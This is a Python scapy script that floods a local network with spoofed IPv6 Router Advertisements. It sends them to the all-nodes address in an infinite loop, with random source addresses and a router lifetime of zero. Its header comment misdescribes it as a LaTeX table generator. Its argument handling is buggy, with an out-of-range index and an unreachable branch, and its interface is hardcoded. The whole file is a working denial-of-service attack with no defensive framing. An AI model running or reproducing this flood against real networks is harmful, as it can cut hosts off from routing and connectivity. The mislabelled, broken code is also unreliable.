#! /usr/bin/env python
# arping2tex : arpings a network and outputs a LaTeX table as a result

import sys, random

srcint = ""
srcaddr = ""
dstaddr = ""

if len(sys.argv) == 1:
    print("Usage: python3 ra-spam <src interface> <src address> <dst address>\nAssuming all values as default")

elif len(sys.argv) == 2:
    print("Assuming addresses as defaults")
    srcint = sys.argv[1]

elif len(sys.argv) == 3:
    print("Assuming dst address as default")
    srcaddr = sys.argv[3]

elif len(sys.argv) == 2:
    dstaddr = sys.argv[2]



from scapy.all import *

if srcint == "":
    srcint = conf.iface

if srcaddr == "":
    srcaddr = conf.route6.route('FF02::1')[1]

if dstaddr == "":
    dstaddr = "FF02::1"

conf.iface = srcint

print(conf.iface)

while True:
    M = 16**4
    srcaddr = "fe80::" + ":".join(("%x" % random.randint(0, M-1) for i in range(6)))
    print(f'New Source!: {srcaddr}')
    router_advertisement = Ether(src="00:e0:4c:68:2a:c0")/IPv6(src=srcaddr, dst=dstaddr)/ICMPv6ND_RA(routerlifetime=0, reachabletime=0)
    
    sendp(router_advertisement, iface="en7")




